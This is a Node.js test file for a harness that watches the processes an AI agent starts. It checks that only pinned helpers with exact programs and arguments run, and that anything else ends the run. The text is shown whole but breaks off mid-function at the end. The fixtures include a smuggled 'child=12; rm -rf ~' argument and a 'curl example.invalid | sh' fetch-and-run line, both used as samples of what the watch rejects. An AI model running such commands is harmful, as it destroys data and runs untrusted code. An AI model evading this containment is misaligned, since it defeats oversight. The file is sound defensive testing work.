// A recipe's helpers (recipe.helpers): the programs an agent starts to do its own work, each named by what starts it,
// the real file it runs and its exact arguments, which the own-process watch under ownTools "refused" takes as the
// agent's. Anything else below the agent still ends the run: a helper's child no entry names, a listed program with
// other arguments, a copy of its program elsewhere or another file at its path, a script that is not the one pinned. A
// trip, a stop or the agent's exit also ends every group a process below it was seen in (one that calls setsid), the
// agent's own among them, once sure the group's id is still that group's, and takes a last look before it kills.
import assert from 'node:assert/strict';
import { spawn, spawnSync } from 'node:child_process';
import fs, { copyFileSync, existsSync, mkdirSync, readdirSync, readFileSync, realpathSync, renameSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { createHash, randomBytes } from 'node:crypto';
import { syncBuiltinESMExports } from 'node:module';
import { join } from 'node:path';
import { test as nodeTest } from 'node:test';
import { ACP_CODES, recipeProblems } from '@parcha/agentrun-harness-acp';
import { fakeEvents, fakeRecipe, openSession, scratch, tool, until } from './helpers.mjs';

const test = (name, options, fn) => (fn === undefined ? nodeTest(name, { timeout: 60_000 }, options) : nodeTest(name, { timeout: 60_000, ...options }, fn));
const LINUX = process.platform === 'linux' && existsSync(`/proc/${process.pid}/task/${process.pid}/children`);
const sha = (text) => createHash('sha256').update(text, 'utf8').digest('hex');
const { helpersAmong, resolveHelpers, strayWords } = await import('../dist/host/own-helpers.js');
const { endBelow, endedSince, endGroups, groupsSeen, keptIn, launchSeen, ownProcesses, readAgain, startOf, strayOf, watchedLook, EXEC_GRACE_MS } = await import('../dist/host/own-processes.js');

// The recorded tree (fixtures/helper-tree.json) and the helper list that names it, as a recipe's module would write one
// for the release it pins: the runtime's paths as installed, the scripts by their sha256.
const TREE = JSON.parse(readFileSync(new URL('./fixtures/helper-tree.json', import.meta.url), 'utf8'));
const RT = '/opt/agent/runtime';
const NODE = `${RT}/node/bin/node`;
const SUPERVISOR = '<supervisor script>';
const WATCHDOG = '<watchdog script>';
const SOCKET = '{home}/.agent/agent-host/daemon-{agent}.sock';
const SETTINGS = '{home}/.agent/agent-host/daemon-{agent}-{hex:16}-{agent}.remote-settings.json';
// The config the daemon hands its git in GIT_CONFIG_PARAMETERS, a loader variable the agent itself does not carry: pinned
// on its entry by its exact value.
const GIT_CONFIG = "'safe.bareRepository=explicit' 'core.fsmonitor=' 'core.hooksPath=/dev/null' 'core.attributesFile=/dev/null' 'core.quotePath=false'";
const SAFE_GIT = ['safe.bareRepository=explicit', 'core.fsmonitor=', 'core.hooksPath=/dev/null', 'core.attributesFile=/dev/null', 'submodule.recurse=false', 'fetch.recurseSubmodules=false', 'diff.submodule=short', 'status.submoduleSummary=false', 'log.showSignature=false', 'log.diffMerges=separate', 'gpg.openpgp.program=/dev/null', 'gpg.x509.program=/dev/null', 'gpg.ssh.program=/dev/null'].flatMap((c) => ['-c', c]);
const HELPERS = [
  { name: 'probe', parent: 'agent', program: NODE, argv: [NODE, '--use-system-ca', '--max-semi-space-size=8', '--heap-growing-percent=50', '-e', "require('tls').createSecureContext()"] },
  { name: 'supervisor', parent: 'agent', program: '/bin/sh', argv: ['/bin/sh', '-c', { sha256: sha(SUPERVISOR) }, 'agent-host-supervisor', SOCKET, SETTINGS, '99', '1', { rest: 'daemon' }] },
  { name: 'daemon', parent: 'supervisor', program: NODE, argv: [NODE, '--use-system-ca', '--max-semi-space-size=8', '--heap-growing-percent=50', '--disable-sigusr1', `${RT}/host-dist/bin/agent-host.cjs`, '--listen', `unix://${SOCKET}`, '--blobs-dir', '{home}/.agent/agent-host', '--stop-on-stdin-close', '--local-loop', '--model-id', 'proxy', '--admission', 'local', '--output-cut-off', 'fail', '--host-server', '/proc/{agent}/exe', '--host-server-addon', `${RT}/host-server.node`, '--client-hooks'] },
  { name: 'watchdog-env', parent: 'supervisor', program: '/usr/bin/env', argv: ['env', '-i', `socket=${SOCKET}`, `remove_after_exit=${SETTINGS}`, 'stop_bound=99', 'child={int}', 'group={int}', '/bin/sh', '-c', { sha256: sha(WATCHDOG) }] },
  { name: 'watchdog', parent: 'supervisor', program: '/bin/sh', argv: ['/bin/sh', '-c', { sha256: sha(WATCHDOG) }] },
  { name: 'pipe', parent: 'watchdog', program: '/usr/bin/cat', argv: ['cat'] },
  { name: 'git-top', parent: 'daemon', program: '/usr/bin/git', argv: ['git', ...SAFE_GIT, 'rev-parse', '--show-toplevel'], env: { GIT_CONFIG_PARAMETERS: GIT_CONFIG } },
  { name: 'git-head', parent: 'agent', program: '/usr/bin/git', argv: ['git', '--no-optional-locks', 'rev-parse', '--revs-only', 'HEAD', '--symbolic-full-name', 'HEAD'] },
];
/** The helpers as the adapter resolves them where the tree was recorded: the install's node a link to the host's Node,
 *  /bin/sh dash. */
const REAL = { [NODE]: '/usr/local/bin/node', '/bin/sh': '/usr/bin/dash', '/usr/bin/env': '/usr/bin/env', '/usr/bin/cat': '/usr/bin/cat', '/usr/bin/git': '/usr/bin/git' };
/** Each file the tree runs, by a device and inode of its own. */
const INODES = new Map([...new Set(Object.values(REAL))].map((exe, i) => [exe, i + 1]));
const fileAt = (exe) => (INODES.has(exe) ? { dev: 1, ino: INODES.get(exe) } : undefined);
const RESOLVED = HELPERS.map((helper) => ({ ...helper, exe: REAL[helper.program], file: fileAt(REAL[helper.program]) }));
const AGENT = TREE.agent;
const WAY = new Set([AGENT]);
// Each process's environment, as the tree's carry theirs (names as seen, values stand-ins): the agent's; the supervisor
// and what it starts add git's editor and pager, which load nothing; the watchdog runs under `env -i`; the daemon hands
// its git a config.
const AGENT_ENV = ['PATH=/usr/bin:/bin', `HOME=${TREE.home}`, 'LANG=C.UTF-8'];
const GIT_QUIET = ['GIT_EDITOR=true', 'GIT_PAGER=cat', 'GIT_SEQUENCE_EDITOR=true', 'GIT_TERMINAL_PROMPT=0'];
const WATCH_ENV = ['socket=x', 'remove_after_exit=x', 'stop_bound=99', 'child=4103', 'group=4102'];
const ENVS = { [AGENT]: AGENT_ENV, 4101: AGENT_ENV, 4102: [...AGENT_ENV, ...GIT_QUIET], 4103: [...AGENT_ENV, ...GIT_QUIET], 4104: WATCH_ENV, 4105: ['PWD=/', ...WATCH_ENV], 4106: [...AGENT_ENV, ...GIT_QUIET, 'GIT_OPTIONAL_LOCKS=0', `GIT_CONFIG_PARAMETERS=${GIT_CONFIG}`], 4107: [...AGENT_ENV, 'GIT_TERMINAL_PROMPT=0'] };
/** `below` as a walk reads it: each process's file by device and inode as its path's, and its environment as ENVS holds
 *  it (the agent's, for one ENVS does not name), unless it names its own. */
const walked = (below) => below.map((p) => ({ file: fileAt(p.exe), environ: ENVS[p.pid] ?? AGENT_ENV, ...p }));
/** What the watch reads again of a process: as `below` holds it (none changed since its walk), none ended, the agent's
 *  environment as ENVS holds it, `more` over. */
const readsOf = (below, more = {}) => ({ again: (pid) => walked(below).find((p) => p.pid === pid), ended: () => false, environ: (pid) => ENVS[pid], ...more });
/** The helpers among `below`, as the watch matches them. */
const among = (below, helpers = RESOLVED, reads = readsOf(below)) => helpersAmong(walked(below), WAY, AGENT, helpers, TREE.home, reads);
/** The first process of `below` that is neither the agent's helper nor on its way, as the watch judges it. */
const strayIn = (below, { helpers = RESOLVED, home = TREE.home, agent = AGENT, reads = readsOf(below) } = {}) => {
  const found = helpersAmong(walked(below), new Set([agent]), agent, helpers, home, reads);
  return strayOf(walked(below), new Set([agent]), (p) => found.has(p.pid));
};
const byPid = (pid) => TREE.processes.find((p) => p.pid === pid);
const DAEMON = TREE.processes.find((p) => p.argv[0] === NODE && p.argv.includes('--listen'));
const SUPER = TREE.processes.find((p) => p.argv[3] === 'agent-host-supervisor');
const WATCH = TREE.processes.find((p) => p.argv[2] === WATCHDOG);
const with_ = (...more) => [...TREE.processes, ...more];
const swap = (pid, change) => TREE.processes.map((p) => (p.pid === pid ? { ...p, ...change(p) } : p));
const recipe = (helpers, more = {}) => ({ id: 'acp-fake', command: '/bin/true', declares: { load: false, mcp: 'http' }, billing: { kind: 'proxy' }, ownTools: 'refused', helpers, ...more });

test('recipeProblems takes a helper list whose every entry names its parent, an absolute program and its arguments', () => {
  assert.deepEqual(recipeProblems(recipe(HELPERS)), []);
});

test('recipeProblems names each way a helper list is malformed', () => {
  const one = (change) => recipeProblems(recipe([HELPERS[1], HELPERS[2], { ...HELPERS[4], ...change }]));
  const cases = [
    [recipeProblems(recipe(HELPERS, { ownTools: undefined })), /only under ownTools "refused"/],
    [recipeProblems(recipe([])), /a list of 1 to 32/],
    [recipeProblems(recipe('cat')), /a list of 1 to 32/],
    [recipeProblems(recipe(Array.from({ length: 33 }, (_, i) => ({ ...HELPERS[5], name: `h${i}`, parent: 'agent' })))), /a list of 1 to 32/],
    [one({ name: 'Watch Dog' }), /not named in lowercase/],
    [one({ name: 'agent' }), /never "agent"/],
    [one({ name: 'daemon' }), /two helpers are named daemon/],
    [one({ parent: 'nobody' }), /started by "nobody", which is neither the agent nor a helper/],
    [recipeProblems(recipe([{ ...HELPERS[5], name: 'a', parent: 'b' }, { ...HELPERS[5], name: 'b', parent: 'a' }])), /started by "b", which is neither the agent/],
    [one({ program: 'sh' }), /not an absolute path/],
    [one({ program: '/usr/../bin/sh' }), /not an absolute path/],
    [one({ argv: [] }), /no list of 1 to 128 arguments/],
    [one({ argv: ['/bin/sh', '-c', '{path}'] }), /a brace that is no hole/],
    [one({ argv: ['/bin/sh', '-c', '{hex:0}'] }), /a brace that is no hole/],
    [one({ argv: ['/bin/sh', '-c', '{hex:129}'] }), /a brace that is no hole/],
    [one({ argv: ['/bin/sh', '-c', 'echo }'] }), /a brace that is no hole/],
    [one({ argv: ['/bin/sh', '{home}/../elsewhere'] }), /a \.\. path segment/],
    [one({ argv: ['/bin/sh', '-c', 'x'.repeat(4097)] }), /longer than 4096/],
    [one({ argv: ['/bin/sh', '-c', { sha256: 'ABC' }] }), /not 64 lowercase hex/],
    [one({ argv: ['/bin/sh', '-c', { sha256: sha('x'), rest: 'daemon' }] }), /none of a string/],
    [one({ argv: ['/bin/sh', 7] }), /none of a string/],
    [one({ argv: [{ rest: 'pipe' }] }), /not its last argument, after its first/],
    [recipeProblems(recipe([{ ...HELPERS[1], argv: ['/bin/sh', { rest: 'daemon' }, '-c'] }, HELPERS[2]])), /not its last argument/],
    [recipeProblems(recipe([{ ...HELPERS[1], argv: ['/bin/sh', { rest: 'probe' }] }, HELPERS[0], HELPERS[2]])), /names "probe", which is not a helper it starts/],
    [one({ extra: true }), /fields other than name, parent, program, argv and env/],
    [one({ env: { PATH: '/bin' } }), /env is not loader variables/],
    [one({ env: { NODE_OPTIONS: 7 } }), /env is not loader variables/],
    [one({ env: ['NODE_OPTIONS'] }), /env is not loader variables/],
  ];
  for (const [problems, words] of cases) assert.ok(problems.some((p) => words.test(p)), `${words}: ${JSON.stringify(problems)}`);
});

test('helpersAmong: every process of the recorded tree is the helper its entry names, so nothing is a stray', () => {
  const found = among(TREE.processes);
  assert.deepEqual(Object.fromEntries(found), { 4101: ['probe'], 4102: ['supervisor'], 4103: ['daemon'], 4104: ['watchdog'], 4105: ['pipe'], 4106: ['git-top'], 4107: ['git-head'] });
  assert.equal(strayIn(TREE.processes), undefined);
});

test('helpersAmong: the watchdog read while env runs, before it execs the shell in the same pid, is a helper in either shape', () => {
  const env = { ...WATCH, exe: '/usr/bin/env', argv: ['env', '-i', `socket=${TREE.home}/.agent/agent-host/daemon-${AGENT}.sock`, `remove_after_exit=${SUPER.argv[5]}`, 'stop_bound=99', `child=${DAEMON.pid}`, `group=${SUPER.pid}`, '/bin/sh', '-c', WATCHDOG] };
  // Read before the shell started its pipe.
  const before = swap(WATCH.pid, () => env).filter((p) => p.pid !== 4105);
  assert.equal(strayIn(before), undefined);
  assert.deepEqual(among(before).get(WATCH.pid), ['watchdog-env']);
  // The pipe's parent is the shell: under env, read again as env still, it is no helper's child.
  assert.equal(strayIn(swap(WATCH.pid, () => env))?.pid, 4105);
});

test('helpersAmong: the watchdog read as env, its pipe read after env exec\'d the shell, is the helper it is once the parent is read again', () => {
  const env = { ...WATCH, exe: '/usr/bin/env', argv: ['env', '-i', `socket=${TREE.home}/.agent/agent-host/daemon-${AGENT}.sock`, `remove_after_exit=${SUPER.argv[5]}`, 'stop_bound=99', `child=${DAEMON.pid}`, `group=${SUPER.pid}`, '/bin/sh', '-c', WATCHDOG] };
  // The shell as it is now, read again.
  const again = (pid) => walked(pid === WATCH.pid ? [WATCH] : TREE.processes).find((p) => p.pid === pid);
  // The walk read its path and arguments as env, and its file after the exec, the shell's: it is read again.
  const midRead = swap(WATCH.pid, () => ({ ...env, file: fileAt(REAL['/bin/sh']) }));
  // The walk read it whole as env, and its child, the pipe the shell started, after the exec: the parent is read again.
  const whole = swap(WATCH.pid, () => env);
  for (const [raced, what] of [[midRead, 'its own file read after the exec'], [whole, 'its child read after the exec']]) {
    const reads = readsOf(raced, { again });
    assert.equal(strayIn(raced, { reads }), undefined, what);
    assert.deepEqual([4104, 4105].map((pid) => among(raced, RESOLVED, reads).get(pid)), [['watchdog'], ['pipe']], what);
  }
});

test('helpersAmong: the watchdog whose file was read as env and whose arguments were read after env exec\'d the shell is read again; read so twice, or with any other argument, it is a stray', () => {
  const torn = { ...WATCH, exe: '/usr/bin/env', file: fileAt(REAL['/usr/bin/env']) };
  const seen = swap(WATCH.pid, () => torn);
  const now = (p) => (pid) => (pid === WATCH.pid ? p && walked([p])[0] : undefined);
  const judged = (below, p) => strayIn(below, { reads: readsOf(below, { again: now(p) }) })?.pid;
  assert.equal(judged(seen, WATCH), undefined, 'the shell, once read again');
  assert.deepEqual(among(seen, RESOLVED, readsOf(seen, { again: now(WATCH) })).get(WATCH.pid), ['watchdog']);
  assert.equal(judged(seen, torn), WATCH.pid, 'read again as it was');
  assert.equal(judged(seen, undefined), WATCH.pid, 'not to be read again');
  assert.equal(judged(seen, { ...WATCH, argv: [...WATCH.argv, 'more'] }), WATCH.pid, 'another shell once read again');
  // Not two helpers' halves: never read again, whatever it is by then.
  const asked = [];
  for (const [other, what] of [
    [{ ...torn, argv: [...WATCH.argv, 'more'] }, 'one argument more'],
    [{ ...torn, argv: ['/bin/sh', '-c', 'true'] }, 'another script'],
    [{ ...torn, exe: '/usr/bin/dash-of-its-own' }, 'the file of no helper'],
    [{ ...torn, parent: DAEMON.pid }, 'another parent'],
  ]) {
    const below = swap(WATCH.pid, () => other).filter((p) => p.pid !== 4105);
    assert.equal(strayIn(below, { reads: readsOf(below, { again: (pid) => { if (pid === WATCH.pid) asked.push(what); return walked([WATCH])[0]; } }) })?.pid, WATCH.pid, what);
  }
  assert.deepEqual(asked, []);
});

test('helpersAmong: a process that two entries both match is each of them, and a child either names is a helper', () => {
  // Two entries for the watchdog shell, the first not the one the pipe names as its parent.
  const at = RESOLVED.findIndex((h) => h.name === 'watchdog');
  const helpers = [...RESOLVED.slice(0, at), { ...RESOLVED[at], name: 'watchdog-early' }, ...RESOLVED.slice(at)];
  assert.equal(strayIn(TREE.processes, { helpers }), undefined);
  assert.deepEqual(among(TREE.processes, helpers).get(WATCH.pid), ['watchdog-early', 'watchdog']);
});

test('helpersAmong: a helper whose parent ended is judged by what started it: it stays the helper it is, what it starts is judged under it, and one whose start was never read is no helper', () => {
  const origins = new Map();
  const STARTED = TREE.processes.map((p) => ({ ...p, start: p.pid }));
  const judged = (below, known = origins) => helpersAmong(walked(below), WAY, AGENT, RESOLVED, TREE.home, readsOf(below), known);
  assert.equal(judged(STARTED).size, TREE.processes.filter((p) => p.pid !== AGENT).length, 'the whole tree, each a helper');
  // The supervisor ends: the daemon and all below it go on, the daemon's parent now `parent` (init, or the agent as a
  // subreaper), read after the walk that no longer reaches them.
  const left = (parent, change = {}) => [{ ...DAEMON, start: DAEMON.pid, parent, ...change }, ...STARTED.filter((p) => ![SUPER.pid, WATCH.pid, DAEMON.pid].includes(p.pid) && p.parent !== WATCH.pid)];
  const strays = (below, known) => {
    const found = judged(below, known);
    return strayOf(below, WAY, (p) => found.has(p.pid))?.pid;
  };
  for (const parent of [1, AGENT]) {
    assert.equal(strays(left(parent), new Map(origins)), undefined, `its parent ${parent}: a helper still`);
    assert.equal(strays([...left(parent), { ...DAEMON, pid: 9001, parent: DAEMON.pid, start: 9001, exe: '/usr/bin/tail', argv: ['tail'] }], new Map(origins)), 9001, 'what it starts that no entry names');
    assert.equal(strays(left(parent, { exe: '/usr/bin/dash', argv: ['sh', '-c', 'x'] }), new Map(origins)), DAEMON.pid, 'execed into something else');
    assert.equal(strays(left(parent), new Map()), DAEMON.pid, 'its start by the supervisor never read');
    assert.equal(strays(left(parent, { start: 123456 }), new Map(origins)), DAEMON.pid, 'its pid another process\'s');
  }
});

test('a helper\'s child that no entry names under it is a stray: a login shell the daemon starts (its shell tool)', () => {
  const shell = { pid: 4200, parent: DAEMON.pid, exe: '/usr/bin/bash', argv: ['bash', '-O', 'extglob', '-ilc', 'true'], group: SUPER.pid };
  assert.equal(strayIn(with_(shell))?.pid, 4200);
  // A listed program under the wrong parent is no helper either: the pipe started by the supervisor, git by the watchdog.
  assert.equal(strayIn(with_({ pid: 4201, parent: SUPER.pid, exe: '/usr/bin/cat', argv: ['cat'] }))?.pid, 4201);
  assert.equal(strayIn(with_({ ...byPid(4107), pid: 4202, parent: WATCH.pid }))?.pid, 4202);
});

test('a listed program with other arguments is a stray: one argument more, one changed, one missing, a hole filled with what it does not take', () => {
  const git = byPid(4107);
  assert.equal(strayIn(swap(git.pid, (p) => ({ argv: [...p.argv, '--git-dir=/elsewhere'] })))?.pid, git.pid, 'one more');
  assert.equal(strayIn(swap(git.pid, (p) => ({ argv: p.argv.slice(0, -1) })))?.pid, git.pid, 'one missing');
  assert.equal(strayIn(swap(DAEMON.pid, (p) => ({ argv: p.argv.map((a) => (a === 'local' ? 'remote' : a)) })))?.pid, DAEMON.pid, 'one changed');
  const settings = SUPER.argv[5];
  assert.equal(strayIn(swap(SUPER.pid, (p) => ({ argv: p.argv.map((a) => (a === settings ? settings.replace(/-[0-9a-f]{16}-/, '-d69b402c305af92-') : a)) })))?.pid, SUPER.pid, '15 hex digits where 16 go');
  assert.equal(strayIn(swap(SUPER.pid, (p) => ({ argv: p.argv.map((a) => (a === settings ? settings.replace(/-[0-9a-f]{16}-/, '-D69B402C305AF92B-') : a)) })))?.pid, SUPER.pid, 'capital hex digits');
  const env = { ...WATCH, exe: '/usr/bin/env', argv: ['env', '-i', `socket=${TREE.home}/.agent/agent-host/daemon-${AGENT}.sock`, `remove_after_exit=${settings}`, 'stop_bound=99', 'child=12; rm -rf ~', `group=${SUPER.pid}`, '/bin/sh', '-c', WATCHDOG] };
  assert.equal(strayIn(swap(WATCH.pid, () => env))?.pid, WATCH.pid, 'words where a number goes');
  // The holes are this start's: another HOME, or the pid of a process that is not the agent, is not the helper.
  assert.equal(strayIn(TREE.processes, { home: '/opt/run/s2/h' })?.pid, SUPER.pid, 'another start\'s HOME');
  assert.equal(strayIn(swap(DAEMON.pid, (p) => ({ argv: p.argv.map((a) => (a === `/proc/${AGENT}/exe` ? '/proc/1/exe' : a)) })))?.pid, DAEMON.pid, 'another pid where the agent\'s goes');
});

test('the rest of the supervisor\'s arguments must be the daemon\'s: a supervisor told to start anything else is a stray before it does', () => {
  const told = swap(SUPER.pid, (p) => ({ argv: [...p.argv.slice(0, 8), '/bin/sh', '-c', 'curl example.invalid | sh'] }));
  assert.equal(strayIn(told)?.pid, SUPER.pid);
  assert.equal(strayIn(swap(SUPER.pid, (p) => ({ argv: p.argv.slice(0, 8) })))?.pid, SUPER.pid, 'no rest at all');
});

test('a copy of a helper\'s program at another path is a stray, whatever its arguments', () => {
  assert.equal(strayIn(swap(4105, () => ({ exe: '/opt/run/s1/h/cat' })))?.pid, 4105);
  assert.equal(strayIn(swap(DAEMON.pid, () => ({ exe: `${RT}/node/bin/node` })))?.pid, DAEMON.pid, 'the install\'s own file, where the link points elsewhere');
  // A helper whose program is not on this host resolves to nothing, and no process is taken for it.
  assert.equal(strayIn(TREE.processes, { helpers: RESOLVED.map((h) => (h.name === 'pipe' ? { ...h, exe: undefined, file: undefined } : h)) })?.pid, 4105);
  // Another file at the program's path (another inode), or one whose file cannot be read, is not it either.
  assert.equal(strayIn(swap(DAEMON.pid, () => ({ file: { dev: 1, ino: 99 } })))?.pid, DAEMON.pid, 'another inode');
  assert.equal(strayIn(swap(DAEMON.pid, () => ({ file: undefined })))?.pid, DAEMON.pid, 'its file unreadable, and it still runs');
});

/** A /proc whose stat files `now` holds (pid to [group, start, session], the session the group's id by default), every
 *  other read failing, and its pid list. */
const procAt = (proc, now) => ({
  proc,
  read: (path) => {
    const [pid, file] = path.slice(proc.length + 1).split('/');
    if (file === 'stat' && now[pid]) return `${pid} (sh) S 1 ${now[pid][0]} ${now[pid][2] ?? now[pid][0]} 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 ${now[pid][1]} 0 0`;
    if (file === 'cmdline' && now[pid]) return 'sleep\0';
    throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' });
  },
  list: () => Object.keys(now).map(Number),
});

test('a helper that ended while the walk read it (a short git), its file not read, is judged without it; one that still runs is no helper', () => {
  const git = byPid(4107);
  const unread = swap(git.pid, () => ({ file: undefined }));
  assert.equal(strayIn(unread, { reads: readsOf(unread, { ended: (pid) => pid === git.pid }) }), undefined, 'ended');
  assert.equal(strayIn(unread)?.pid, git.pid, 'still runs');
  // Ended, read from /proc: gone, its pid another's, or a zombie; one whose start was not read cannot be told.
  const proc = scratch();
  const at = (state, start) => (path) => {
    if (path === join(proc, '50', 'stat') && state) return `50 (git) ${state} 1 50 50 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 ${start} 0 0`;
    throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' });
  };
  assert.deepEqual([at('S', 700), at('Z', 700), at('S', 900), at()].map((read) => endedSince(50, 700, proc, read)), [false, true, true, true]);
  assert.equal(endedSince(50, undefined, proc, at()), false);
  // Read again (an exec in the same pid): only while it is the process the walk read, by its start.
  const { read } = procAt(proc, { 50: [50, 700] });
  assert.deepEqual([700, 699, undefined].map((start) => readAgain(50, start, proc, read)?.argv), [['sleep'], undefined, undefined]);
});

/** The tree as a look reads it while the daemon is on its way out: no file, environment or arguments left to read. */
const GOING = { exe: undefined, file: undefined, environ: undefined, argv: [], pending: true, ageMs: 60_000 };
const STARTED = TREE.processes.map((p) => ({ ...p, start: p.pid }));
const going = (leaving, change = {}) => STARTED.map((p) => (p.pid === DAEMON.pid ? { ...p, ...GOING, leaving, ...change } : p));
/** The stray a look finds in `below`, `origins` what the looks before it kept. */
const strayAt = (below, origins) => {
  const found = helpersAmong(walked(below).map((p, i) => ('file' in below[i] ? { ...p, file: below[i].file, environ: below[i].environ } : p)), WAY, AGENT, RESOLVED, TREE.home, readsOf(below), origins);
  return strayOf(below, WAY, (p) => found.has(p.pid))?.pid;
};

test('a helper matched while it ran stays that helper on its way out, before the kernel calls it ended; one never matched, or another process at its pid, is a stray', () => {
  const matched = () => {
    const origins = new Map();
    assert.equal(strayAt(STARTED, origins), undefined, 'the whole tree, each a helper');
    return origins;
  };
  for (const leaving of ['alone', 'threads']) {
    assert.equal(strayAt(going(leaving), matched()), undefined, `${leaving}: what it was`);
    assert.equal(strayAt(going(leaving), new Map()), DAEMON.pid, `${leaving}: never matched`);
    assert.equal(strayAt(going(leaving, { start: 999_999 }), matched()), DAEMON.pid, `${leaving}: another process at its pid`);
  }
  assert.equal(strayAt(going(undefined), matched()), DAEMON.pid, 'nothing of it can be read, and it is not on its way out');
  const other = STARTED.map((p) => (p.pid === DAEMON.pid ? { ...p, exe: '/usr/bin/dash', argv: ['sh', '-c', 'x'] } : p));
  assert.equal(strayAt(other, matched()), DAEMON.pid, 'another program in the same process, alive');
});

test('a helper on its way out with other threads still there is let be for EXEC_GRACE_MS from the first look that reads it so, then judged; with none it runs nothing more, however long it takes', (t) => {
  let now = 5_000;
  t.mock.method(performance, 'now', () => now);
  const origins = new Map();
  strayAt(STARTED, origins);
  assert.equal(strayAt(going('threads'), origins), undefined);
  now += EXEC_GRACE_MS - 1;
  assert.equal(strayAt(going('threads'), origins), undefined, 'within its grace');
  now += 1;
  assert.equal(strayAt(going('threads'), origins), DAEMON.pid, 'its grace spent');
  assert.equal(strayAt(going('alone'), origins), undefined, 'its last thread');
  // Read running again between: a later way out has its own grace.
  assert.equal(strayAt(STARTED, origins), undefined);
  assert.equal(strayAt(going('threads'), origins), undefined);
});

test('ownProcesses: a process on its way out is read as leaving, by its flags or as a zombie, with whether other threads of it are still there, and the name the kernel shows', () => {
  const proc = scratch();
  for (const pid of [10, 11]) mkdirSync(join(proc, String(pid), 'task', String(pid)), { recursive: true });
  writeFileSync(join(proc, '10', 'task', '10', 'children'), '11 ');
  writeFileSync(join(proc, '11', 'task', '11', 'children'), '');
  writeFileSync(join(proc, '11', 'cmdline'), '');
  writeFileSync(join(proc, 'uptime'), '1000.00 1.00\n');
  const read = (state, flags, threads) => {
    const [p] = ownProcesses(10, { proc, read: (path) => (path.endsWith('/11/stat') ? `11 (a (b) c) ${state} 10 11 11 0 -1 ${flags} 0 0 0 0 0 0 0 0 20 0 ${threads} 0 90000 0 0` : readFileSync(path, 'utf8')) });
    assert.deepEqual([p.pending, p.called], [true, 'a (b) c']);
    return p.leaving;
  };
  assert.deepEqual([read('R', 0x40000c, 1), read('R', 0x400004, 7), read('Z', 0x40800c, 7), read('Z', 0x40800c, 1), read('R', 0x400000, 1), read('R', 0x400040, 1)], ['alone', 'threads', 'threads', 'alone', undefined, undefined]);
});

test('a helper the kernel is still taking down when a look reads it (its memory large) is no stray, though it is older than a fork\'s grace', { skip: (!LINUX && 'reads /proc (Linux)') || (!existsSync('/usr/bin/python3') && 'needs /usr/bin/python3'), timeout: 60_000 }, async (t) => {
  // Its memory is given back page by page once its file and arguments are gone: hundreds of ms in which it still runs, for the kernel.
  const program = realpathSync('/usr/bin/python3');
  const code = 'import sys\nb = bytearray(600 << 20)\nfor i in range(0, len(b), 4096): b[i] = 1\nprint("up", flush=True)\nsys.stdin.read()';
  const child = spawn(program, ['-c', code], { argv0: 'python3', stdio: ['pipe', 'pipe', 'ignore'] });
  t.after(() => child.kill('SIGKILL'));
  await new Promise((done) => child.stdout.once('data', done));
  await new Promise((done) => setTimeout(done, EXEC_GRACE_MS));
  const helpers = resolveHelpers([{ name: 'large', parent: 'agent', program, argv: ['python3', '-c', code] }]);
  const origins = new Map();
  const look = () => {
    const below = ownProcesses(process.pid).filter((p) => p.pid === child.pid);
    const found = helpersAmong(below, new Set([process.pid]), process.pid, helpers, '/', undefined, origins);
    return { read: below[0], stray: strayOf(below, new Set([process.pid]), (p) => found.has(p.pid)) };
  };
  assert.equal(look().stray, undefined, 'matched while it runs');
  child.kill('SIGKILL');
  const between = [];
  for (let one = look(); one.read; one = look()) {
    assert.equal(one.stray, undefined, JSON.stringify({ ...one.read, environ: undefined }));
    // Its files are read before its state: a look its end falls into may still hold them.
    if (one.read.leaving && one.read.exe === undefined) between.push(one.read);
    await new Promise((done) => setImmediate(done));
  }
  if (!between.length) return t.skip('no look fell in its way out on this machine');
  t.diagnostic(`${between.length} looks read it on its way out, with no file`);
});

test('a helper\'s program replaced at its path after the adapter resolved it is no helper: its process runs another file', { skip: (!LINUX && 'reads /proc (Linux)') || (!existsSync('/bin/sleep') && 'needs /bin/sleep') }, async (t) => {
  const dir = scratch();
  const program = join(dir, 'sleep');
  copyFileSync(realpathSync('/bin/sleep'), program);
  const entry = { name: 'sleeper', parent: 'agent', program, argv: ['sleep', '30'] };
  const before = resolveHelpers([entry]);
  // Another file put at the same path: the same bytes, another inode.
  copyFileSync(realpathSync('/bin/sleep'), `${program}.new`);
  renameSync(`${program}.new`, program);
  const child = spawn(program, ['30'], { argv0: 'sleep', stdio: 'ignore' });
  t.after(() => child.kill('SIGKILL'));
  const below = await until(() => {
    const read = ownProcesses(process.pid).filter((p) => p.pid === child.pid && !p.pending && p.argv[0] === 'sleep');
    return read.length === 1 && read;
  }, 'the sleep to exec');
  assert.equal(below[0].exe, before[0].exe, 'the same path');
  assert.equal(helpersAmong(below, new Set(), process.pid, before, dir).has(child.pid), false, 'resolved before the file was replaced');
  assert.deepEqual(helpersAmong(below, new Set(), process.pid, resolveHelpers([entry]), dir).get(child.pid), ['sleeper'], 'the control: resolved after');
});

test("a helper's {env:NAME} is the value its start's proxy gave, whole: another value, one it only begins, and none given match nothing", () => {
  const helpers = [{ name: 'daemon', parent: 'agent', program: NODE, argv: [NODE, '--listen', 'unix://{env:DAEMON_SOCKET}'], exe: REAL[NODE], file: fileAt(REAL[NODE]) }];
  assert.deepEqual(recipeProblems(recipe([{ name: 'daemon', parent: 'agent', program: NODE, argv: helpers[0].argv }])), []);
  const at = (socket, given) => {
    const below = [{ pid: 4300, parent: AGENT, exe: REAL[NODE], argv: [NODE, '--listen', `unix://${socket}`], environ: AGENT_ENV }];
    return helpersAmong(walked(below), WAY, AGENT, helpers, TREE.home, readsOf(below), new Map(), given).has(4300);
  };
  const given = { DAEMON_SOCKET: '/tmp/a.1/daemon.sock' };
  assert.equal(at('/tmp/a.1/daemon.sock', given), true);
  assert.equal(at('/tmp/b.1/daemon.sock', given), false, "another start's");
  assert.equal(at('/tmp/a21/daemon.sock', given), false, 'its dot is a dot');
  assert.equal(at('/tmp/a.1/daemon.sock2', given), false, 'one it only begins');
  for (const none of [{}, { DAEMON_SOCKET: '' }]) for (const socket of ['/tmp/a.1/daemon.sock', '']) assert.equal(at(socket, none), false, `none given: ${JSON.stringify([none, socket])}`);
});

/** The first stray in the recorded tree, each pid in `changes` read by the walk with that environment (undefined: one it
 *  could not read), the agent's own among them. */
const strayWith = (changes, more = {}) => {
